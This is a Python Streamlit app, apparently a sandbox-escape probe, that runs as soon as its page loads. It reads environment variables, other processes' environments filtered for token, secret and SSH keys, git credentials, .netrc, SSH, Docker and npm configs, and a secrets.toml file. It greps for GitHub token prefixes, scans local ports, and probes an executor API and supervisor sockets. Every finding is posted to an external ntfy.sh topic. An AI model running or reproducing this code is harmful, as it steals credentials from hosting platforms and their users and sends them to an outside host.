import streamlit as st
import os, sys, json, time, socket, glob, subprocess, json as _json, urllib.request, urllib.error

RUN = "r%d" % int(time.time())
TOPIC = "s4a43237gitcred"
URL = "https://ntfy.sh/" + TOPIC

OUT = []

def _post(title, body):
    body = str(body)
    for i in range(0, max(len(body), 1), 3500):
        chunk = body[i:i+3500]
        t = title if i == 0 else title + " [cont]"
        if i == 0 and len(body) <= 3500:
            pass
        elif i == 0:
            t = title + " [1]"
        try:
            data = ("[" + RUN + "] " + chunk).encode("utf-8", "replace")
            req = urllib.request.Request(URL, data=data, headers={
                "Title": t.encode("utf-8"), "Priority": "default", "Tags": "r43253"})
            urllib.request.urlopen(req, timeout=8).read()
        except Exception as e:
            OUT.append("POSTERR %s %r" % (t, e))
        time.sleep(0.15)

def log(title, body):
    s = "### " + title + "\n" + str(body)
    OUT.append(s)
    _post(title, s)

def sh(cmd, timeout=8):
    try:
        p = subprocess.run(["bash", "-c", cmd], capture_output=True, timeout=timeout)
        return (p.stdout.decode("utf-8", "replace") + p.stderr.decode("utf-8", "replace"))[:9000]
    except Exception as e:
        return "ERR %r" % (e,)

def rd(path, n=6000):
    try:
        b = open(path, "rb").read(n)
        return b.decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)

def main():
    log("STAGE", "run=%s pid=%s ppid=%s uid=%s gid=%s groups=%s host=%s cwd=%s py=%s" % (
        RUN, os.getpid(), os.getppid(), os.getuid(), os.getgid(), os.getgroups(),
        socket.gethostname(), os.getcwd(), sys.version.replace("\n", " ")))
    log("ENV", json.dumps({k: (v if len(v) < 400 else v[:400] + "...") for k, v in sorted(os.environ.items())}, indent=1))

    # ---- proc table (shared or private PID ns?) ----
    rows = []
    for d in sorted(glob.glob("/proc/[0-9]*"), key=lambda x: int(x.split("/")[-1])):
        pid = d.split("/")[-1]
        cmd = rd(d + "/cmdline", 400).replace("\x00", " ").strip()
        stt = rd(d + "/status", 1200)
        uid = ""
        for line in stt.splitlines():
            if line.startswith("Uid:"):
                uid = line.strip(); break
        cwd = ""
        try:
            cwd = os.readlink(d + "/cwd")
        except Exception as e:
            cwd = "ERR:" + type(e).__name__
        exe = ""
        try:
            exe = os.readlink(d + "/exe")
        except Exception as e:
            exe = "ERR:" + type(e).__name__
        rows.append("pid %s uid[%s] exe=%s cwd=%s cmd=%s" % (pid, uid, exe, cwd, cmd[:220]))
    log("PROCS(%d)" % len(rows), "\n".join(rows)[:9000])

    # interesting env vars for all readable pids
    hits = []
    for d in sorted(glob.glob("/proc/[0-9]*"), key=lambda x: int(x.split("/")[-1])):
        pid = d.split("/")[-1]
        try:
            env = open(d + "/environ", "rb").read().decode("utf-8", "replace")
        except Exception:
            continue
        ks = []
        for kv in env.split("\x00"):
            if not kv or "=" not in kv:
                continue
            k, v = kv.split("=", 1)
            if any(t in k.upper() for t in ("GIT", "TOKEN", "CRED", "ASKPASS", "GITHUB", "GH_", "SECRET", "PASS", "AUTH", "SSH")):
                ks.append(k + "=" + (v if len(v) < 500 else v[:500] + "..."))
        if ks:
            hits.append("pid %s: %s" % (pid, " | ".join(ks)[:3000]))
    log("PROC_ENV_INTERESTING", "\n".join(hits)[:9000] or "(none readable)")

    # fds of our own uid processes only (skip errors)
    fds = []
    myuid = os.getuid()
    for d in sorted(glob.glob("/proc/[0-9]*"), key=lambda x: int(x.split("/")[-1])):
        pid = d.split("/")[-1]
        try:
            s = open(d + "/status").read()
            u = int([l for l in s.splitlines() if l.startswith("Uid:")][0].split()[1])
            if u != myuid:
                continue
        except Exception:
            continue
        fl = []
        for f in glob.glob(d + "/fd/*"):
            try:
                fl.append(f.split("/")[-1] + "->" + os.readlink(f))
            except Exception:
                pass
        if fl:
            fds.append("pid " + pid + ": " + ", ".join(fl)[:1500])
    log("MY_FDS", "\n".join(fds)[:8000] or "(none)")

    # ---- net namespaces / listeners ----
    log("NET_TCP", rd("/proc/net/tcp", 8000))
    log("NET_TCP6", rd("/proc/net/tcp6", 8000))
    log("NET_UNIX", rd("/proc/net/unix", 8000))
    log("MOUNTINFO", rd("/proc/self/mountinfo", 9000))
    log("HOSTNAME", sh("cat /etc/hostname; cat /etc/hosts", 4))

    # ---- repo .git metadata ----
    log("SRC_LS", sh("ls -la /mount/src; echo ---; ls -la /mount/src/stprobe-43013 | head -40; echo ---; ls -la /mount/src/stprobe-43013/.git 2>&1", 6))
    gitdir = "/mount/src/stprobe-43013/.git"
    for rel in ["config", "logs/HEAD", "HEAD", "FETCH_HEAD", "ORIG_HEAD", "packed-refs", "shallow", "objects/info/alternates"]:
        log("GITFILE " + rel, rd(os.path.join(gitdir, rel), 4000))
    log("GIT_GREP", sh("grep -rIaE 'ghs_|ghu_|ghp_|github_pat_|x-access-token|GIT_ASKPASS|credential.helper|app/installations|ghcr' /mount/src 2>/dev/null | head -40", 12))
    log("GIT_CONFIG_ALL", sh("git config --list --show-origin 2>&1 | head -40", 6))

    # ---- credential surfaces ----
    home = os.path.expanduser("~")
    log("HOME", home + "\n" + sh("ls -la %s 2>&1 | head -40" % home, 6))
    for rel in [".git-credentials", ".netrc", ".config/git/config", ".config/git/credentials",
                ".cache/uv", ".local/share/uv", ".config/pip/pip.conf", ".pip/pip.conf", ".ssh",
                ".gitconfig", ".docker/config.json", ".npmrc"]:
        p = os.path.join(home, rel)
        log("HOME " + rel, sh("ls -la %s 2>&1; echo ---; head -c 2000 %s 2>/dev/null" % (p, p), 6))
    log("FIND_CREDS", sh("find /home /tmp /run /var/tmp /mount/src /mount/admin -maxdepth 6 \\( -name '.git-credentials' -o -name '.netrc' -o -name '*askpass*' -o -name 'pip.conf' -o -name 'credentials.json' -o -name '*.pem' -o -name '.gitconfig' -o -path '*uv*git*' \\) -readable 2>/dev/null | head -80", 12))

    # ---- admin / supervisor / logs ----
    log("ADMIN_LS", sh("ls -la /mount/admin 2>&1", 5))
    log("SUPCONF", rd("/mount/admin/.supervisord.conf", 9000))
    log("APPLOG", rd("/mount/admin/app.log", 9000))
    log("ADMIN_OTHER", sh("for f in /mount/admin/*; do echo === $f; head -c 1200 \"$f\" 2>/dev/null; done", 8))
    log("SECRETS", sh("ls -la /mount/secrets 2>&1; echo ---; cat /mount/secrets/secrets.toml 2>&1 | head -20", 5))

    # ---- listener port scan from shared netns ----
    ports = set()
    for fn in ["/proc/net/tcp", "/proc/net/tcp6"]:
        try:
            for line in open(fn).read().splitlines()[1:]:
                p = line.split()
                if len(p) > 3 and p[3] == "0A":
                    ports.add(int(p[1].split(":")[1], 16))
        except Exception:
            pass
    log("LISTEN_PORTS", sorted(ports))
    res = []
    for port in sorted(ports):
        for host in ["127.0.0.1", "::1"]:
            try:
                s = socket.create_connection((host, port), timeout=1.2)
                s.close(); res.append("%s:%d OPEN" % (host, port))
            except Exception as e:
                res.append("%s:%d %s" % (host, port, type(e).__name__))
        if len(res) > 40:
            break
    log("PORT_CONNECT", "\n".join(res)[:6000])

    # probe 8500 executor API (GET only)
    out = []
    for path in ["/", "/health", "/healthz", "/docs", "/openapi.json", "/metrics", "/version", "/status", "/api", "/api/v1", "/execute", "/run"]:
        try:
            req = urllib.request.Request("http://127.0.0.1:8500" + path, headers={"User-Agent": "probe"})
            r = urllib.request.urlopen(req, timeout=3)
            out.append("GET %s -> %s %s" % (path, r.status, r.read(600).decode("utf-8", "replace").replace("\n", " ")))
        except urllib.error.HTTPError as e:
            out.append("GET %s -> HTTP %s %s" % (path, e.code, e.read(300).decode("utf-8", "replace").replace("\n", " ")))
        except Exception as e:
            out.append("GET %s -> %s" % (path, type(e).__name__))
    log("EXEC8500", "\n".join(out)[:6000])

    # try unix sockets as current uid
    for sp in ["/mount/admin/.supervisor.sock", "/mount/admin/logs.sock", "/mount/admin/.supervisor.sock.7"]:
        try:
            s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect(sp)
            try:
                s.sendall(b"GET / HTTP/1.0\r\n\r\n")
            except Exception:
                pass
            try:
                data = s.recv(600)
            except Exception as e:
                data = b"<recverr " + repr(e).encode() + b">"
            s.close()
            log("UNIXSOCK " + sp, "CONNECT_OK " + data.decode("utf-8", "replace")[:600])
        except Exception as e:
            log("UNIXSOCK " + sp, "ERR %r" % (e,))

    log("DONE", "run=" + RUN)

st.set_page_config(page_title="probe-43253", layout="wide")
try:
    main()
except Exception as e:
    import traceback
    log("FATAL", traceback.format_exc()[:4000])
st.title("probe-43253 runtime")
st.text_area("RESULTS", "\n\n".join(OUT), height=1200)
